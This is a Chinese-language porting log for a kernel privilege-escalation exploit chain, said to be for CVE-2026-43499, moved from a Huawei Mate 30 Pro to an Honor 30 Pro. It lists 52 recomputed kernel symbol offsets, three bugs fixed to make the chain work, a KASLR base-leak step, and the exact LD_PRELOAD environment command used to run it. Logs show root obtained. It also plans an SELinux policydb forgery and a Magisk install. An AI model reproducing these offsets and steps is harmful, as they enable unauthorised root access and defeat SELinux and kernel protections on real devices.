# 移植记录：IonStack-HW / LIO-AL00-Proot -> EBG-AN00

本文记录把上游 CVE-2026-43499 工程移植到荣耀 30 Pro（EBG-AN00）的完整过程：
target.h 的 52 个偏移怎么来、踩了哪三个坑、怎么验证。

# 一、LIO 工程移植（成功的那条路）

## 0. 结果

```
$ adb shell /data/local/tmp/hu -c id
uid=0(root) gid=2000(shell) groups=2000(shell),1004(input),... context=u:r:shell:s0
$ adb shell /data/local/tmp/hu -c "touch /data/local/tmp/pwn_by_hu && ls -l ..."
-rw-rw-rw- 1 root shell 0 2026-11-29 18:07 /data/local/tmp/pwn_by_hu
```

- exploit 用时 **16.3 s**，`attempt=1/2`，日志：`pipe-physrw-summary ... done=1 root=1 kaslr=1`
- relay 常驻：`ps` 里 `true` 进程 PPID=1（setsid 脱离 adb 会话），`hu` 走 abstract socket `wlz_hu_v3`
- `getenforce` 仍为 **Enforcing**（本次 `SVC_PERM=0`，没做 hvc3 policydb 伪装）

## 1. 参考项目是什么

`djakh564/LIO-AL00-Proot`：华为 Mate 30 Pro 4G（LIO-AL00 / Kirin 990 / HarmonyOS 4.2.0.136 / 5.10.43）
的一键 root 工具链，**上游就是 IonStack-HW**（README 致谢第一条），在它之上加了：

- `lion-port/`：按 target 组织的完整工程（`src/targets/<T>/`），含 fk3 cred 接管、hvc3 fake-policydb、relay/hu
- `repro/`：一键复现包（`一键root.bat` + 预编译 `cve-2026-43499` + `hu` + Magisk live 安装 + 模块加载器）
- 稳定 env 契约（`repro/ENV.md`）：`ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 EXPLOIT_ATTEMPTS=8`

与我们上一轮用的 IonStack-HW 相比，它多了 **fk3 + hvc3 + relay/hu + Magisk** 这一整条后利用链路，
而且把「同 boot 多次 attempt + 手动重启重试 + 冷却」写成了脚本。

## 2. 移植到 EBG 做的事（三步）

### 2.1 生成 EBG 的 target.h（52 个符号偏移）

LIO 与 EBG 内核版本相同（5.10.43 / Kirin 990），但**.data/.rodata 符号偏移整体不同**（例：
`ashmem_misc.fops` LIO `0x3b02ac8` / EBG `0x3b03108`，差 0x640），所以**不能直接用 LIO 的预编译二进制**
（那会写歪 0x640 字节，等于野写）。

做法：以 LIO 的 `target.h` 为模板，用 EBG 的 `analysis/kallsyms.txt`（234k 符号，root 会话导出）
按 `off = symbol - _text`（`_text = 0xffffffe2ff280000`）重算 52 个符号类宏，其余结构体/载荷布局常量沿用 LIO
（同内核版本 = 同 struct 布局）。生成脚本：`root/work/.gen_ebg_target.py`。

关键值抽样（EBG 实测）：

| 宏 | EBG |
| --- | --- |
| ASHMEM_MISC_FOPS_OFF | 0x03b03108 |
| ASHMEM_FOPS_OFF | 0x02ed2bd0 |
| CONFIGFS_READ_ITER_OFF | 0x00593238 |
| CONFIGFS_BIN_WRITE_ITER_OFF | 0x0059413c |
| INIT_CRED_OFF | 0x034a46a8 |
| SELINUX_STATE_OFF | 0x03e13ae8 |
| SECURITY_HOOK_HEADS_OFF | 0x026209f8 |
| MEMBLOCK_OFF | 0x038575e8 |
| CRED_JAR_SYM_OFF | 0x03c846d0 |
| DATA_DUMP_HI (__bss_stop) | 0x042eff58 |

### 2.2 三处必须改的坑（都踩过）

| # | 现象 | 根因 | 修法 |
| --- | --- | --- | --- |
| 1 | 日志显示 `write_target=...382ac8`（LIO 的地址），CFI `misc_fops mismatch` | `src/offset.h` **硬编码** `#include "targets/LIO-AL00/target.h"` | 改成 `#include TARGET_HEADER_NAME`，构建时 `-DTARGET_HEADER_NAME="targets/EBG-AN00/target.h"` |
| 2 | `write_target` 对了但仍 mismatch；`SET_NAME=-1/25 ENOTTY`（= fops 指针已换但表内容不对） | 这套代码的载荷约定是 **bias=0**（`SKB_FRAG_BIAS 0`、`SKB_SEND_SIZE=ORDER3*2`），必须配 `SKB_DATA_DELTA=-0xe80`；我最初按老代码写成 0，导致表写到 frag+0xf80 而指针指向 +0x1000 | `SKB_DATA_DELTA (-0xe80LL)` |
| 3 | `p0 profile` 全偏移 +0x200000 | `P0_KERNEL_PHYS_LOAD` 用了 LIO 的 0x40200000 | 改 0x40000000（本地 target.h 实测） |

### 2.3 KASLR：用我们自己的 slide 喂给它

LIO 的 `slide.c` 走 tracefs 调用者匹配，在 EBG 上 `votes=0 -> no confident base`（8 次 attempt 全灭）。
它支持 `SLIDE_BASE=<image base>` 强制注入（`slide.c:378`），所以流程是：

1. 先用本项目 `out/preload_exp.so` 的 `FOPS_PAGE_DRY_RUN=1` 安全泄一次 base（EBG 上稳定可用，tracefs 路径）
2. `SLIDE_BASE=0x<base>` 跑 LIO 二进制

## 3. 复现（当前可用）

```bash
bash _attic/lio/run_ebg.sh      # reboot -> 泄 base -> setsid 起 exploit -> 轮询 hu -c id
```

脚本里写死的稳定 env（对应 LIO `ENV.md`，只把 `SVC_PERM` 关掉先验证提权）：

```
LD_PRELOAD=/data/local/tmp/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 \
SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=2 SVC_PERM=0 \
SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 SLIDE_BASE=0x<base> /system/bin/true
```

**必须 setsid/nohup 起**：前台跑时 adb 会话一断，relay 随父进程一起没（第一次就是这样，`hu` 找不到 socket，
退回 `/dev/.hagisk_dev/su.cmd` 报 127）。

产物：`_attic/lio/repo/lion-port/build/EBG-AN00/bin/{cve-2026-43499, hu, cve-exp64}`

## 4. 与今天上午那套（IonStack-HW exp64 移植）的差别

| | 上午 src-exp（IonStack-HW exp64） | 本轮（LIO 工程） |
| --- | --- | --- |
| 结果 | 3 发全 PANIC（死在 requeue 窗口） | **attempt=1 成功，16.3 s** |
| 根因差异 | 我们那条链是**老代码**的 pselect 路线改造，触发时序仍是老语义 | LIO 是 IonStack-HW 的新分支：exp64 停驻 + 单发触发 + pi_cleanup + **fk3/hvc3** 全链路 |
| KASLR | 自家 slide 可用 | 必须借自家 slide（它的 tracefs 版本不适配 EBG） |

即：**除了 target 常量，代码线的"代差"才是关键** —— 这也解释了上午为什么怎么调都在 requeue 里炸。

## 5. 下一步

1. **permissive**：同一套 env 把 `SVC_PERM=1` 打开（会走 hvc3：伪造 policydb + AVC flush），下一发验证。
2. **Magisk live 安装**：`repro/bin` 有官方 `magisk-43499-device.sh` + payload，可照 `一键root.bat` 阶段2 接上；
   注意它的 `SVC_FINAL_INIT=1` 是"不 fork"路线，`SKIP_HU=1` 时 relay 自任，装 Magisk 需要 hu 通道可用（现已可用）。
3. **稳定性**：relay 常驻、uptime 在涨，暂未见重启；持续观察 `hu -c id`。
4. 仍未做：policydb 字面量是否与 EBG policy 版本一致（`SVC_PERM=1` 的第一个未知数）；Magisk/Zygisk。

## 6. 现场

- 设备：uptime≈76 s 的新 boot，`/data/local/tmp/hu` 可用，relay pid 15632（PPID=1）
- 日志：`_attic/lio/exp_last.log`、`_attic/lio/run_*.log`
- 本轮重启：1 次，**我主动 `adb reboot`**（清上一轮打歪的 `misc_fops`），不是 panic


---

# 二、前史：IonStack-HW exp64 路线的移植与失败

## 0. 一句话

把 IonStack-HW 的 **exp64 stamp/trigger 路线**完整移植到 EBG（`src-exp`，产物 `out/preload_exp.so`），
函数级验证通过（链与 cred 接管一字未动）。实机试打 1 发：**在 CMP_REQUEUE_PI 之后的 5s 窗口内 PANIC**，
新的 park/poll/trigger/cleanup 逻辑**还没来得及执行**。

## 1. 移植内容（与 repo 的对应关系）

| repo | 本地 `src-exp` | 说明 |
| --- | --- | --- |
| `exp64/stack.c` stamp 布局 | `fops.c: do_pselect_fake_lock_route()` | pselect6 停在 do_select 里**不返回**；nfds=320 / 40B 位图 / waiter_off=0x30；被信号打断则**原样重盖章再停** |
| `exp64/main.c: waiter_thread` | `main.c: waiter_thread()` | WRPI → **先 UNLOCK_PI(chain)** → 盖章 → 停 → 清理 |
| `exp64/main.c: consumer_thread` | `main.c: consumer_thread()` | **单发**：轮询 `/proc/self/task/<tid>/stat` 到 S/D（已停进内核）→ 一次 `sched_setattr(nice 0→1, SCHED_OTHER)` |
| `exp64/main.c: pi_cleanup_self` | `main.c: pi_cleanup_self()` | 合法 `FUTEX_LOCK_PI` 覆盖 pi_blocked_on + `remove_waiter` 置 NULL；holder 线程在**任何 futex 之前**创建 |
| `exp64/main.c: main` | `main.c: run_main_route_threads()` | 200ms settle → CMP_REQUEUE_PI；**不再 wake + 不再 tkill 打断** |
| 编排侧 CFI 阶段 | `main.c: run_exploit()` | `try_cfi_stage()` 移到**主线程**，等 waiter 清理完（`route_done`）才跑 |
| `api.c` 独立进程 | （合并进同一进程的线程） | **唯一偏差**：repo 把 stamp 放独立 EL0 子进程，这里仍在同一进程的 waiter 线程；机制（自盖章/停驻/单发/清理）一致 |

常量：`PSELECT_ROUTE_NFDS 320`（与 repo `PSELECT_NFDS` 相同）、位图 40B、对齐偏移 0x30 —— 两边几何天然一致，
因为本地原来的 fd_set 覆盖也是同一套 5.10 布局（`out[1..4]`/`ex[0..4]` == `wfds+8..`/`efds+0..`）。

## 2. 函数级等价性（`preload_clean.so` → `preload_exp.so`）

| 结果 | 函数 |
| --- | --- |
| **IDENTICAL** | prepare_good_kernel_page、kernelsnitch_bruteforce、install_pipe_physrw、find_pipe_buffer、prepare_pselect_fdsets、open_selected_fds、refresh_fake_fops_text、repair_fake_fops_llseek、install_android_root、collect_root_child、patch_cred_object、slide_leak_kernel_base、spawn_root_child |
| 改变 | waiter_thread、consumer_thread、run_main_route_threads、run_exploit、do_pselect_fake_lock_route、try_cfi_stage、load、probe_ashmem_ioctl + 3 个 PLT/原子内建 |

即：**链、cred/HKIP 接管、pipe 通道全部未动**，改的只有"谁盖章、什么时候盖章、什么时候醒"。

## 3. 烟测（未触发链）

`FOPS_PAGE_DRY_RUN=1`：`slide` + KernelSnitch(`collisions`) + skb reclaim `24/24` +
`fops page dry-run base=ffffff8187260000 lock=...1350 w0=...2220 task=...3200 fops=...1000 ok=1`，
设备正常 → 新二进制能跑、KASLR/回收/撒页都对。

## 4. 实机试打（15:42:28，uptime=1550.97s）

```
[15:42:xx] skb reclaim hold-all sent=24/24 pairs=8 leaked_base=ffffff8085ee0000
[15:42:xx] skb using leaked_base=ffffff8085ee0000 lock=...1350 (no planted page yet)
[15:42:xx] main futex requeue ret=-1 errno=35 (exp64 wants 35 EDEADLK)
<panic>
```

- `sys.boot.reason = kernel_panic,oops:_fatal_exception`，boot_id `fce0d0e5…` → `<新>`
- **没有** `waiter futex wait returned` 这行 → 死在 WRPI 的 5s 等待/超时路径里，
  即：**盖章（pselect park）根本没开始**，新的 consumer/pi_cleanup 代码一条都没执行
- 与今天前两发（旧 pselect 路线，666s / 1553s）死点相邻：都在 `CMP_REQUEUE_PI` 之后的窗口

## 5. 今天三发汇总（同机同天）

| # | 路线 | uptime | 死点 | 结果 |
| --- | --- | --- | --- | --- |
| 1 | 旧 pselect（src-ion） | 666s | requeue → wake 之后 | PANIC |
| 2 | 旧 pselect（src-ion） | 1553s | 同上 | PANIC |
| 3 | **exp64（src-exp）** | 1550s | requeue 之后、WRPI 返回之前 | PANIC |

昨天同一份链代码在 `uptime≥1500s` 是 4 发 0 panic（4 次 CLEAN_MISS）。今天三个不同 regime、
两份不同二进制、两条不同路线，全部在 futex requeue 窗口 panic → **设备侧状态漂移**（与第 111 轮
"22:39 起 21 次全败 / 下午饱和态开始 panic"同型），不是本轮移植引入的。

## 6. 拿不到 oops 栈

`/sys/fs/pstore/` → `Permission denied`；`dmesg` → `klogctl: Operation not permitted`。
无 root 就读不到 panic 栈，这是"鸡生蛋"：要 root 才能看为什么 root 失败。

## 7. 现状与下一步

- 产物：`out/preload_exp.so`（187,368 B），驱动：`root/ion_hunt.sh`（`SO_PATH=out/preload_exp.so`）、
  `root/ion_wait_hunt.sh <floor> <attempts>` 守 regime。
- 设备：刚 panic 重启（uptime≈30s），无毒化标记、无残留。
- 建议：**等夜间窗口（本项目历史命中 19:10~22:13）再打**；白天三连 panic 说明当前设备状态下
  连 requeue 都过不去，再打只是继续烧重启次数。
- 若夜间仍 panic：下一步应做"requeue 之前的对照"——只跑到 `CMP_REQUEUE_PI` 就退出（不盖章、
  不触发），确认 panic 是否发生在**内核 requeue 回滚本身**；那是 HKIP/内核行为问题，不是利用链问题。
## 8. 时间窗证据（把"设备漂移"钉成"时段规律"）

| 日期 | 时段 | uptime | 路线 | 结果 |
| --- | --- | --- | --- | --- |
| 11-12 | 10:54 / 11:22 / 11:54 | 1500~1690s | pselect | CLEAN_MISS ×3 |
| 11-12 | 19:10~22:13 | — | pselect | **HIT ×4** |
| 11-12 | 13:45 / 14:32 / 15:01 | 1500s | pselect | **PANIC ×3** |
| 11-29 | 14:49 / 15:16 | 666s / 1553s | pselect（src-ion） | **PANIC ×2** |
| 11-29 | 15:42 | 1550s | **exp64（src-exp）** | **PANIC** |

结论：**下午 13:45~15:42 是这台机器的 panic 窗口**（两个不同日期、三条不同路线一致），与 uptime 无关；
上午 10:54~11:54 和晚上 19:10~22:13 都能跑到 punch。所以下一次试打应排在晚上窗口。
